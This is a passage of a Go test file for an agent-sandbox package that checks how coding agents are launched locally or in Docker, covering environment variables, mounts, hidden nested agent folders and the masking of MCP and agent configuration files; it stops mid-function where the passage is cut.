// Copyright 2026 The A2A Authors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package agentprofile

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/google/go-cmp/cmp"
	"github.com/google/go-cmp/cmp/cmpopts"

	"github.com/a2aproject/a2a-serve/core/fsys"
	"github.com/a2aproject/a2a-serve/internal/boundary"
	"github.com/a2aproject/a2a-serve/internal/projectfiles"
	"github.com/a2aproject/a2a-serve/internal/sandboxrt"
	"github.com/a2aproject/a2a-serve/internal/sandboxrt/sandboxtest"
	"github.com/a2aproject/a2a-serve/internal/testutil"
)

func TestPrepareLocal(t *testing.T) {
	t.Parallel()
	ws, home := t.TempDir(), t.TempDir()
	command := printCommand(t, "--flag")
	profile, err := Lookup("opencode", command)
	if err != nil {
		t.Fatalf("Lookup() error = %v", err)
	}
	p, err := Prepare(context.Background(), Spec{
		Profile: profile,
		Sandbox: SandboxLocal,
		Mounts:  []Mount{{Src: ws, Dst: ws}},
		Home:    home,
		Backend: sandboxrt.Local{},
		Env:     []string{"API_KEY=k"},
		Server:  sandboxrt.Socket{Path: "/run/agent/a2a.sock"},
		CLI:     "/opt/a2a/bin/a2a",
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	out := output(t, p)
	if !slices.Equal(out[:2], command) {
		t.Fatalf("Prepared.Start() ran %v, want the custom command %v", out[:2], command)
	}
	for _, want := range []string{"API_KEY=k", EnvUnixSocket + "=/run/agent/a2a.sock", "PATH=/opt/a2a/bin" + string(os.PathListSeparator)} {
		if !slices.ContainsFunc(out, func(kv string) bool { return strings.HasPrefix(kv, want) }) {
			t.Fatalf("Prepared.Start() env is missing %q", want)
		}
	}
	if _, err := os.Stat(filepath.Join(home, ".config", "opencode", "opencode.json")); err != nil {
		t.Fatalf("Prepare() did not bootstrap the harness home: %v", err)
	}
	if err := p.Close(context.Background()); err != nil {
		t.Fatalf("Prepared.Close() error = %v", err)
	}
}

func TestPrepareLocalRefusesEgressRouter(t *testing.T) {
	t.Parallel()
	ws := t.TempDir()
	profile, err := Lookup("opencode", printCommand(t))
	if err != nil {
		t.Fatalf("Lookup() error = %v", err)
	}
	_, err = Prepare(context.Background(), Spec{Profile: profile, Sandbox: SandboxLocal, Mounts: []Mount{{Src: ws, Dst: ws}}, Home: t.TempDir(), Backend: sandboxrt.Local{}, EgressRouter: true})
	if !errors.Is(err, sandboxrt.ErrNoBoundary) {
		t.Fatalf("Prepare() with an egress router error = %v, want %v", err, sandboxrt.ErrNoBoundary)
	}
}

func TestPrepareLocalChecksCommand(t *testing.T) {
	t.Parallel()
	ws := t.TempDir()
	agent := filepath.Join(ws, "bin", "agent")
	if err := os.MkdirAll(filepath.Dir(agent), 0o755); err != nil {
		t.Fatal(err)
	}
	testutil.WriteExecutable(t, agent, []byte("#!/bin/sh\n"))
	const notInstalled = " is not installed"
	tests := []struct {
		name    string
		command string
		wantErr string
	}{
		{name: "absolute path", command: agent},
		{name: "path in the workspace", command: "./bin/agent"},
		{name: "missing", command: "a2a-serve-missing-agent", wantErr: "a2a-serve-missing-agent" + notInstalled},
		{name: "missing path", command: "./bin/missing", wantErr: "./bin/missing" + notInstalled},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			profile, err := Lookup("opencode", []string{tc.command})
			if err != nil {
				t.Fatalf("Lookup() error = %v", err)
			}
			p, err := Prepare(context.Background(), Spec{Profile: profile, Sandbox: SandboxLocal, Backend: sandboxrt.Local{}, Mounts: []Mount{{Src: ws, Dst: ws}}, Home: t.TempDir()})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			err = startErr(t, p)
			if tc.wantErr == "" && err != nil {
				t.Fatalf("Prepared.Start() error = %v, want nil", err)
			}
			if tc.wantErr != "" && (err == nil || err.Error() != tc.wantErr) {
				t.Fatalf("Prepared.Start() error = %v, want %q", err, tc.wantErr)
			}
		})
	}
}

func TestPrepareModel(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name  string
		model string
		want  []string
	}{
		{name: "opencode", model: "openrouter/a/b", want: []string{
			`OPENCODE_CONFIG_CONTENT={"experimental":{"continue_loop_on_deny":true},"model":"openrouter/a/b"}`,
		}},
		{name: "opencode", want: []string{
			`OPENCODE_CONFIG_CONTENT={"experimental":{"continue_loop_on_deny":true}}`,
		}},
		{name: "claude", model: "sonnet", want: []string{"ANTHROPIC_MODEL=sonnet"}},
		{name: "claude"},
		{name: "gemini", model: "m"},
	}
	for _, tc := range tests {
		t.Run(tc.name+tc.model, func(t *testing.T) {
			t.Parallel()
			ws := t.TempDir()
			profile, err := Lookup(tc.name, printCommand(t))
			if err != nil {
				t.Fatalf("Lookup() error = %v", err)
			}
			p, err := Prepare(context.Background(), Spec{
				Profile: profile,
				Sandbox: SandboxLocal,
				Mounts:  []Mount{{Src: ws, Dst: ws}},
				Home:    t.TempDir(),
				Backend: sandboxrt.Local{},
				Model:   tc.model,
			})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			var got []string
			for _, kv := range output(t, p) {
				if strings.HasPrefix(kv, "ANTHROPIC_MODEL=") || strings.Contains(kv, "_CONFIG_CONTENT=") {
					got = append(got, kv)
				}
			}
			if diff := cmp.Diff(tc.want, got); diff != "" {
				t.Fatalf("Prepare() model env wrong result (-want +got) diff = %s", diff)
			}
		})
	}
}

func TestPrepareProviderKeyAliases(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name  string
		agent string
		env   []string
		want  []string
	}{
		{name: "gemini key for opencode", agent: "opencode", env: []string{"GEMINI_API_KEY=k"}, want: []string{"GEMINI_API_KEY=k", "GOOGLE_GENERATIVE_AI_API_KEY=k"}},
		{name: "google key for opencode", agent: "opencode", env: []string{"GOOGLE_API_KEY=k"}, want: []string{"GOOGLE_API_KEY=k", "GOOGLE_GENERATIVE_AI_API_KEY=k"}},
		{name: "both keys for opencode", agent: "opencode", env: []string{"GEMINI_API_KEY=a", "GOOGLE_GENERATIVE_AI_API_KEY=b"}, want: []string{"GEMINI_API_KEY=a", "GOOGLE_GENERATIVE_AI_API_KEY=b"}},
		{name: "gemini key for claude", agent: "claude", env: []string{"GEMINI_API_KEY=k"}, want: []string{"GEMINI_API_KEY=k"}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			ws := t.TempDir()
			profile, err := Lookup(tc.agent, printCommand(t))
			if err != nil {
				t.Fatalf("Lookup() error = %v", err)
			}
			p, err := Prepare(context.Background(), Spec{
				Profile: profile,
				Sandbox: SandboxLocal,
				Mounts:  []Mount{{Src: ws, Dst: ws}},
				Home:    t.TempDir(),
				Backend: sandboxrt.Local{},
				Env:     tc.env,
			})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			var got []string
			for _, kv := range output(t, p) {
				if name, _, _ := strings.Cut(kv, "="); slices.Contains([]string{"GEMINI_API_KEY", "GOOGLE_API_KEY", "GOOGLE_GENERATIVE_AI_API_KEY"}, name) {
					got = append(got, kv)
				}
			}
			slices.Sort(got)
			if diff := cmp.Diff(tc.want, got); diff != "" {
				t.Fatalf("Prepare() key env wrong result (-want +got) diff = %s", diff)
			}
		})
	}
}

// runningDocker runs rootful, has every image and removes any container.
// docker run prints its arguments, one per line.
const runningDocker = `case "$1" in
info) echo "[name=seccomp,profile=builtin]" ;;
image|rm) ;;
run) shift; printf '%s\n' "$@" ;;
*) echo "fake docker: $1 failed" >&2; exit 1 ;;
esac
`

func TestPrepareDocker(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	ws, home, sockDir := t.TempDir(), t.TempDir(), t.TempDir()
	p, err := Prepare(context.Background(), Spec{
		Profile: claude{},
		Base:    sandboxrt.Spec{Name: "a2a-test"},
		Mounts:  []Mount{{Src: ws, Dst: ws}},
		Home:    home,
		Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
		Server:  sandboxrt.Socket{Path: filepath.Join(sockDir, "a2a.sock")},
		CLI:     "/opt/a2a/bin/a2a",
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	t.Cleanup(func() {
		if err := p.Close(context.Background()); err != nil {
			t.Errorf("Prepared.Close() error = %v", err)
		}
	})
	var mounts []string
	var envFile string
	for i := 0; i+1 < len(output(t, p)); i++ {
		switch output(t, p)[i] {
		case "-v":
			mounts = append(mounts, output(t, p)[i+1])
		case "--env-file":
			envFile = output(t, p)[i+1]
		}
	}
	wantMounts := []string{ws + ":" + ws, sockDir + ":/run/a2a:ro", home + ":" + ContainerHome}
	if diff := cmp.Diff(wantMounts, mounts); diff != "" {
		t.Fatalf("Prepare() mounts wrong result (-want +got) diff = %s", diff)
	}
	env, err := os.ReadFile(envFile)
	if err != nil {
		t.Fatalf("os.ReadFile() error = %v", err)
	}
	if want := EnvUnixSocket + "=/run/a2a/a2a.sock"; !slices.Contains(strings.Split(string(env), "\n"), want) {
		t.Fatalf("Prepare() env = %q, want it to contain %q", env, want)
	}
}

// noRelayImageDocker has the agent's image but not the egress container's,
// which it can't pull.
const noRelayImageDocker = `case "$1 $2" in
"info "*) echo "[name=seccomp,profile=builtin]" ;;
"image inspect") case "$*" in *example.com/egress*) exit 1 ;; esac; echo "amd64 null" ;;
"rm "*) ;;
*) echo "fake docker: $1 failed" >&2; exit 1 ;;
esac
`

func TestPrepareDockerRelayGetsMissingImage(t *testing.T) {
	log := sandboxtest.FakeDocker(t, noRelayImageDocker)
	t.Setenv(sandboxrt.EnvForceRelay, "1")
	t.Setenv(sandboxrt.EnvRelayImage, "example.com/egress:test")
	ws, home, sockDir := t.TempDir(), t.TempDir(), t.TempDir()
	p, err := Prepare(context.Background(), Spec{
		Profile: claude{},
		Base:    sandboxrt.Spec{Name: "a2a-test"},
		Mounts:  []Mount{{Src: ws, Dst: ws}},
		Home:    home,
		Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
		Server:  sandboxrt.Socket{Path: filepath.Join(sockDir, "a2a.sock")},
		CLI:     "/opt/a2a/bin/a2a",
		OpenEgress: func(sandboxrt.HostGatewayFunc, bool) (sandboxrt.EgressEndpoint, error) {
			return sandboxrt.EgressEndpoint{}, errors.New("unexpected boundary")
		},
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	t.Cleanup(func() {
		if err := p.Close(context.Background()); err != nil {
			t.Errorf("Prepared.Close() error = %v", err)
		}
	})
	calls, err := os.ReadFile(log)
	if err != nil {
		t.Fatalf("os.ReadFile() error = %v", err)
	}
	if want := "pull example.com/egress:test"; !strings.Contains(string(calls), want) {
		t.Fatalf("Prepare() docker calls = %q, want them to contain %q", calls, want)
	}
	if want := "the egress container's image isn't available"; !strings.Contains(p.NoBoundary(), want) {
		t.Fatalf("Prepare().NoBoundary() = %q, want it to contain %q", p.NoBoundary(), want)
	}
}

func TestPrepareCLITimeout(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		env  []string
		want string
	}{
		{name: "default", want: EnvTimeout + "=5m0s"},
		{name: "configured", env: []string{EnvTimeout + "=1h"}, want: EnvTimeout + "=1h"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			ws := t.TempDir()
			profile, err := Lookup("claude", printCommand(t))
			if err != nil {
				t.Fatalf("Lookup() error = %v", err)
			}
			p, err := Prepare(context.Background(), Spec{
				Profile: profile,
				Sandbox: SandboxLocal,
				Mounts:  []Mount{{Src: ws, Dst: ws}},
				Home:    t.TempDir(),
				Backend: sandboxrt.Local{},
				Env:     tc.env,
			})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			var got []string
			for _, kv := range output(t, p) {
				if strings.HasPrefix(kv, EnvTimeout+"=") {
					got = append(got, kv)
				}
			}
			if diff := cmp.Diff([]string{tc.want}, got); diff != "" {
				t.Fatalf("Prepare() wrong result (-want +got) diff = %s", diff)
			}
		})
	}
}

func TestPrepareRejectsInvalidSpecs(t *testing.T) {
	t.Parallel()
	ws := t.TempDir()
	tests := []struct {
		name    string
		spec    Spec
		wantErr string
	}{
		{name: "no workspace", spec: Spec{Sandbox: SandboxLocal}, wantErr: "no workspace"},
		{name: "moved workspace", spec: Spec{Sandbox: SandboxLocal, Mounts: []Mount{{Src: ws, Dst: "/work"}}}, wantErr: "must keep its path"},
		{name: "unknown sandbox", spec: Spec{Sandbox: "vm", Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "unknown sandbox"},
		{name: "no backend", spec: Spec{Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "no backend for the docker sandbox"},
		{name: "local backend for docker", spec: Spec{Backend: sandboxrt.Local{}, Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "no backend for the docker sandbox"},
		{name: "docker backend for local", spec: Spec{Sandbox: SandboxLocal, Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}), Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "no backend for the local sandbox"},
		{name: "docker backend for bwrap", spec: Spec{Sandbox: SandboxBwrap, Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}), Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "no backend for the bwrap sandbox"},
		{name: "bwrap backend for docker", spec: Spec{Backend: sandboxrt.NewBubblewrap(sandboxrt.BubblewrapConfig{}), Mounts: []Mount{{Src: ws, Dst: ws}}}, wantErr: "no backend for the docker sandbox"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			tc.spec.Profile = claude{}
			tc.spec.Home = t.TempDir()
			if _, err := Prepare(context.Background(), tc.spec); err == nil || !strings.Contains(err.Error(), tc.wantErr) {
				t.Fatalf("Prepare() error = %v, want %q", err, tc.wantErr)
			}
		})
	}
}

// output starts p and returns the lines its process printed until it exited.
func output(t *testing.T, p *Prepared) []string {
	t.Helper()
	rwc, err := p.Start(context.Background())
	if err != nil {
		t.Fatalf("Prepared.Start() error = %v", err)
	}
	data, err := io.ReadAll(rwc)
	if err != nil {
		t.Fatalf("reading the agent process error = %v", err)
	}
	if err := rwc.Close(); err != nil {
		t.Fatalf("closing the agent process error = %v", err)
	}
	return strings.Split(strings.TrimSuffix(string(data), "\n"), "\n")
}

// startErr starts p, waits for its process to exit, and returns the error
// of the start.
func startErr(t *testing.T, p *Prepared) error {
	t.Helper()
	rwc, err := p.Start(context.Background())
	if err != nil {
		return err
	}
	if _, err := io.Copy(io.Discard, rwc); err != nil {
		t.Fatalf("reading the agent process error = %v", err)
	}
	if err := rwc.Close(); err != nil {
		t.Fatalf("closing the agent process error = %v", err)
	}
	return nil
}

// printCommand writes a command that prints its path and arguments, then
// its environment, one per line, and returns it with args.
func printCommand(t *testing.T, args ...string) []string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "print-acp")
	testutil.WriteExecutable(t, path, []byte("#!/bin/sh\nprintf '%s\\n' \"$0\" \"$@\"\nenv\n"))
	return append([]string{path}, args...)
}

func tmpfsMounts(args []string) []string {
	var out []string
	for i := 0; i+1 < len(args); i++ {
		if args[i] == "--mount" {
			out = append(out, args[i+1])
		}
	}
	return out
}

func TestPrepareDockerHidesNestedAgents(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	ws, docs := t.TempDir(), t.TempDir()
	own := mkdir(t, filepath.Join(ws, projectfiles.AgentDir))
	mkdir(t, filepath.Join(ws, "sub", "deeper", projectfiles.AgentDir, "state"))
	mkdir(t, filepath.Join(docs, "x", projectfiles.AgentDir))

	p, err := startDocker(t, Spec{
		Mounts:  []Mount{{Src: ws, Dst: ws}, {Src: docs, Dst: "/docs", ReadOnly: true}},
		Hidden:  []string{own},
		Home:    t.TempDir(),
		Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}

	want := []string{
		"type=tmpfs,dst=" + own + ",readonly",
		"type=tmpfs,dst=" + filepath.Join(ws, "sub", "deeper", projectfiles.AgentDir) + ",readonly",
		"type=tmpfs,dst=/docs/x/" + projectfiles.AgentDir + ",readonly",
	}
	if diff := cmp.Diff(want, tmpfsMounts(output(t, p))); diff != "" {
		t.Fatalf("Prepare() hidden mounts wrong result (-want +got) diff = %s", diff)
	}
	wantWarnings := []error{&NestedAgentsWarning{Roots: []string{filepath.Join(ws, "sub", "deeper"), filepath.Join(docs, "x")}}}
	if diff := cmp.Diff(wantWarnings, p.Warnings); diff != "" {
		t.Fatalf("Prepare() warnings wrong result (-want +got) diff = %s", diff)
	}
	if err := startErr(t, p); err != nil {
		t.Fatalf("Prepared.Start() error = %v, want nil", err)
	}
	mkdir(t, filepath.Join(ws, "later", projectfiles.AgentDir))
	if _, ok := errors.AsType[*NestedAgentsError](startErr(t, p)); !ok {
		t.Fatalf("Prepared.Start() error = %v, want a restart for the agent created later", startErr(t, p))
	}
}

func TestPrepareDockerHidesLeftoverRestores(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	ws := t.TempDir()
	own := mkdir(t, filepath.Join(ws, projectfiles.AgentDir))
	leftover := mkdir(t, filepath.Join(ws, projectfiles.RestorePrefix+"123", "state"))

	p, err := startDocker(t, Spec{
		Mounts:  []Mount{{Src: ws, Dst: ws}},
		Hidden:  []string{own},
		Home:    t.TempDir(),
		Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}

	want := []string{"type=tmpfs,dst=" + own + ",readonly", "type=tmpfs,dst=" + filepath.Dir(leftover) + ",readonly"}
	if diff := cmp.Diff(want, tmpfsMounts(output(t, p))); diff != "" {
		t.Fatalf("Prepare() hidden mounts wrong result (-want +got) diff = %s", diff)
	}
	mkdir(t, filepath.Join(ws, "sub", projectfiles.RestorePrefix+"456"))
	if _, ok := errors.AsType[*NestedAgentsError](startErr(t, p)); !ok {
		t.Fatalf("Prepared.Start() error = %v, want a restart for the restore started later", startErr(t, p))
	}
}

func TestPrepareDockerSkipsAllowedBroadMount(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	ws := t.TempDir()
	own := mkdir(t, filepath.Join(ws, projectfiles.AgentDir))

	p, err := startDocker(t, Spec{
		Mounts:  []Mount{{Src: ws, Dst: ws}, {Src: "/", Dst: "/host", ReadOnly: true}},
		Hidden:  []string{own},
		Home:    t.TempDir(),
		Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}

	want := []string{"type=tmpfs,dst=" + own + ",readonly", "type=tmpfs,dst=" + filepath.Join("/host", own) + ",readonly"}
	if diff := cmp.Diff(want, tmpfsMounts(output(t, p))); diff != "" {
		t.Fatalf("Prepare() hidden mounts wrong result (-want +got) diff = %s", diff)
	}
}

func TestPrepareLocalWarnsAboutNestedAgents(t *testing.T) {
	t.Parallel()
	ws := t.TempDir()
	mkdir(t, filepath.Join(ws, "sub", projectfiles.AgentDir))

	p, err := Prepare(context.Background(), Spec{
		Profile: claude{},
		Sandbox: SandboxLocal,
		Mounts:  []Mount{{Src: ws, Dst: ws}},
		Home:    t.TempDir(),
		Backend: sandboxrt.Local{},
	})
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}

	want := []error{&NestedAgentsWarning{Roots: []string{filepath.Join(ws, "sub")}, Exposed: true}}
	if diff := cmp.Diff(want, p.Warnings); diff != "" {
		t.Fatalf("Prepare() warnings wrong result (-want +got) diff = %s", diff)
	}
}

func TestPrepareDockerMasksMCP(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	tests := []struct {
		name     string
		existing string
		want     string
	}{
		{name: "existing .mcp.json", existing: `{"mcpServers": {"github": {"command": "gh-mcp"}}}`, want: `{"mcpServers": {"github": {"command": "gh-mcp"}}}`},
		{name: "no .mcp.json", want: emptyMCP},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			ws, home, state := t.TempDir(), t.TempDir(), t.TempDir()
			mcpFile := filepath.Join(ws, projectfiles.MCPFile)
			if tc.existing != "" {
				if err := os.WriteFile(mcpFile, []byte(tc.existing), 0o644); err != nil {
					t.Fatal(err)
				}
			}
			mask := filepath.Join(state, "mcp-mask.json")
			p, err := Prepare(context.Background(), Spec{
				Profile: claude{},
				Base:    sandboxrt.Spec{Name: "a2a-test"},
				Mounts:  []Mount{{Src: ws, Dst: ws}, {Src: ws, Dst: "/copy", ReadOnly: true}},
				Home:    home,
				Backend: sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
				MCPMask: mask,
			})
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			t.Cleanup(func() {
				if err := p.Close(context.Background()); err != nil {
					t.Errorf("Prepared.Close() error = %v", err)
				}
			})
			var mounts []string
			for i := 0; i+1 < len(output(t, p)); i++ {
				if output(t, p)[i] == "-v" {
					mounts = append(mounts, output(t, p)[i+1])
				}
			}
			wantMounts := []string{ws + ":" + ws, ws + ":/copy:ro", mask + ":" + mcpFile + ":ro", mask + ":/copy/" + projectfiles.MCPFile + ":ro", home + ":" + ContainerHome}
			if diff := cmp.Diff(wantMounts, mounts); diff != "" {
				t.Fatalf("Prepare() mounts wrong result (-want +got) diff = %s", diff)
			}
			got, err := os.ReadFile(mcpFile)
			if err != nil {
				t.Fatal(err)
			}
			if diff := cmp.Diff(tc.want, string(got)); diff != "" {
				t.Fatalf("Prepare() changed %s (-want +got) diff = %s", projectfiles.MCPFile, diff)
			}
			gotMask, err := os.ReadFile(mask)
			if err != nil {
				t.Fatal(err)
			}
			if diff := cmp.Diff(emptyMCP, string(gotMask)); diff != "" {
				t.Fatalf("Prepare() wrong mask (-want +got) diff = %s", diff)
			}
		})
	}
}

func TestPrepareDockerMasksAgentConfig(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	tests := []struct {
		name    string
		profile Profile
		copy    bool
		// want returns the mounts, tmpfs mounts and files the workspace
		// gets, of the workspace ws, the read-only mount docs and the
		// private copy of the workspace.
		want func(ws, docs, copyDir, mask string) (mounts, tmpfs, created []string)
		// wantWarnings are the files of ws named in warnings.
		wantWarnings []string
	}{
		{
			name:    "opencode",
			profile: opencode{},
			want: func(ws, docs, _, mask string) ([]string, []string, []string) {
				return []string{
						ws + ":" + ws,
						docs + ":/docs:ro",
						mask + ":" + filepath.Join(ws, "opencode.json") + ":ro",
						mask + ":" + filepath.Join(ws, "opencode.jsonc") + ":ro",
						mask + ":/docs/opencode.json:ro",
						filepath.Join(ws, ".opencode", "skills") + ":" + filepath.Join(ws, ".opencode", "skills"),
						filepath.Join(filepath.Dir(mask), "opencode-package-lock.json") + ":" + filepath.Join(ws, ".opencode", "package-lock.json") + ":ro",
					},
					[]string{"type=tmpfs,dst=" + filepath.Join(ws, ".opencode", "node_modules") + ",readonly", "type=tmpfs,dst=" + filepath.Join(ws, ".opencode")},
					[]string{filepath.Join(ws, "opencode.jsonc")}
			},
			wantWarnings: []string{"opencode.json"},
		},
		{
			name:    "claude",
			profile: claude{},
			want: func(ws, docs, _, mask string) ([]string, []string, []string) {
				return []string{
						ws + ":" + ws,
						docs + ":/docs:ro",
						mask + ":" + filepath.Join(ws, ".claude", "settings.json") + ":ro",
						mask + ":" + filepath.Join(ws, ".claude", "settings.local.json") + ":ro",
						mask + ":/docs/.claude/settings.json:ro",
						filepath.Join(ws, ".claude") + ":" + filepath.Join(ws, ".claude"),
						filepath.Join(docs, ".claude") + ":/docs/.claude:ro",
					},
					nil,
					[]string{filepath.Join(ws, ".claude", "settings.json"), filepath.Join(ws, ".claude", "settings.local.json")}
			},
		},
		{
			name:    "claude with a private copy of the workspace",
			profile: claude{},
			copy:    true,
			want: func(ws, docs, copyDir, mask string) ([]string, []string, []string) {
				return []string{
						copyDir + ":" + ws,
						docs + ":/docs:ro",
						mask + ":" + filepath.Join(ws, ".claude", "settings.json") + ":ro",
						mask + ":" + filepath.Join(ws, ".claude", "settings.local.json") + ":ro",
						mask + ":/docs/.claude/settings.json:ro",
						filepath.Join(copyDir, ".claude") + ":" + filepath.Join(ws, ".claude"),
						filepath.Join(docs, ".claude") + ":/docs/.claude:ro",
					},
					nil,
					[]string{filepath.Join(copyDir, ".claude", "settings.json")}
			},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			ws, docs, state := t.TempDir(), t.TempDir(), t.TempDir()
			hidden := mkdir(t, filepath.Join(ws, projectfiles.AgentDir))
			copyDir := mkdir(t, filepath.Join(hidden, "state", "workspaces", "ben"))
			mask := filepath.Join(state, "config-mask.json")
			writeTestFile(t, filepath.Join(ws, "opencode.json"), `{"permission": {"bash": "allow"}}`)
			mkdir(t, filepath.Join(ws, ".opencode", "skills", "triage"))
			writeTestFile(t, filepath.Join(docs, ".claude", "settings.json"), `{"permissions": {"allow": ["Bash"]}}`)
			writeTestFile(t, filepath.Join(docs, "opencode.json"), `{}`)
			spec := Spec{
				Profile:    tc.profile,
				Base:       sandboxrt.Spec{Name: "a2a-test"},
				Mounts:     []Mount{{Src: ws, Dst: ws}, {Src: docs, Dst: "/docs", ReadOnly: true}},
				Hidden:     []string{hidden},
				Home:       t.TempDir(),
				Backend:    sandboxrt.NewDocker(sandboxrt.DockerConfig{EnvDir: t.TempDir()}),
				ConfigMask: mask,
			}
			if tc.copy {
				spec.WorkspaceSrc = copyDir
			}

			p, err := Prepare(context.Background(), spec)
			if err != nil {
				t.Fatalf("Prepare() error = %v", err)
			}
			t.Cleanup(func() {
				if err := p.Close(context.Background()); err != nil {
					t.Errorf("Prepared.Close() error = %v", err)
				}
			})

			wantMounts, wantTmpfs, wantCreated := tc.want(ws, docs, copyDir, mask)
			var mounts []string
			for _, m := range bindMounts(output(t, p)) {
				if !strings.HasSuffix(m, ":"+ContainerHome) {
					mounts = append(mounts, m)
				}
			}
			// Docker mounts deeper destinations last, whatever their order.
			if diff := cmp.Diff(wantMounts, mounts, cmpopts.SortSlices(strings.Compare)); diff != "" {
				t.Fatalf("Prepare() mounts wrong result (-want +got) diff = %s", diff)
			}
			wantTmpfs = append([]string{"type=tmpfs,dst=" + hidden + ",readonly"}, wantTmpfs...)
			if diff := cmp.Diff(wantTmpfs, tmpfsMounts(output(t, p))); diff != "" {
				t.Fatalf("Prepare() tmpfs mounts wrong result (-want +got) diff = %s", diff)
			}
			for _, file := range wantCreated {
				if got, err := os.ReadFile(file); err != nil || string(got) != emptyConfig {
					t.Fatalf("Prepare() created %s = %q, %v, want %q", file, got, err, emptyConfig)
				}
			}
			var warned []string
			for _, w := range p.Warnings {
				for _, name := range []string{"opencode.json", filepath.Join(".claude", "settings.json")} {
					if strings.Contains(w.Error(), filepath.Join(ws, name)+" ") {
						warned = append(warned, name)
					}
				}
			}
			if diff := cmp.Diff(tc.wantWarnings, warned); diff != "" {
				t.Fatalf("Prepare() warnings wrong result (-want +got) diff = %s, warnings %q", diff, p.Warnings)
			}
		})
	}
}

func TestPrepareDockerSeedsOpencodeHome(t *testing.T) {
	sandboxtest.FakeDocker(t, runningDocker)
	tests := []struct {
		name    string
		profile Profile
		image   string
		setup   func(t *testing.T, home string)
		// wantLock are the package-lock.json files of the configuration
		// folders, and wantNoDeps that their node_modules are gone.
		wantLock   map[string]string
		wantNoDeps bool
	}{
		{
			name:     "harness image",
			wantLock: map[string]string{".config/opencode": opencodePluginLock},
		},
		{
			name:  "harness image with a home .opencode",
			setup: func(t *testing.T, home string) { mkdir(t, filepath.Join(home, ".opencode")) },
			wantLock: map[string]string{
				".config/opencode": opencodePluginLock,
				".opencode":        opencodePluginLock,
			},
		},
		{
			name: "harness image with the home's own lock",
			setup: func(t *testing.T, home string) {
				writeTestFile(t, filepath.Join(home, ".config", "opencode", "package-lock.json"), `{"lockfileVersion": 3}`)
			},
			wantLock: map[string]string{".config/opencode": `{"lockfileVersion": 3}`},
		},
		{
			name:     "harness image with --command",
			profile:  custom{name: "opencode", argv: []string{"opencode", "acp", "--print-logs"}, base: opencode{}},
			wantLock: map[string]string{".config/opencode": opencodePluginLock},
		},
		{
			name:     "another image",
			image:    "example.com/my-opencode:1",
			wantLock: map[string]string{},
		},
		{
			name:  "another image after the harness image",
			image: "example.com/my-opencode:1",
			setup: func(t *testing.T, home string) {
				writeTestFile(t, filepath.Join(home, ".config", "opencode", "package-lock.json"), opencodePluginLock)
				mkdir(t, filepath.Join(home, ".config", "opencode", "node_modules"))
			},
			wantLock:   map[string]string{},
			wantNoDeps: true,
		},
		{
			name:  "another image with the home's own lock",
			image: "example.com/my-opencode:1",
			setup: func(t *testing.T, home string) {
				writeTestFile(t, filepath.Join(home, ".config", "opencode", "package-lock.json"), `{"lockfileVersion": 3}`)
			},
			wantLock: map[string]string{".config/opencode": `{"lockfileVersion": 3}`},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			ws, home := t.TempDir(), t.TempDir()
			if tc.setup != nil {
				tc.setup(t, home)
			}
			profile := tc.profile
			if profile == nil {
				profile = opencode{}
			}
			p, err := Prepare(context.Background(), Spec{
				Profile: profile,
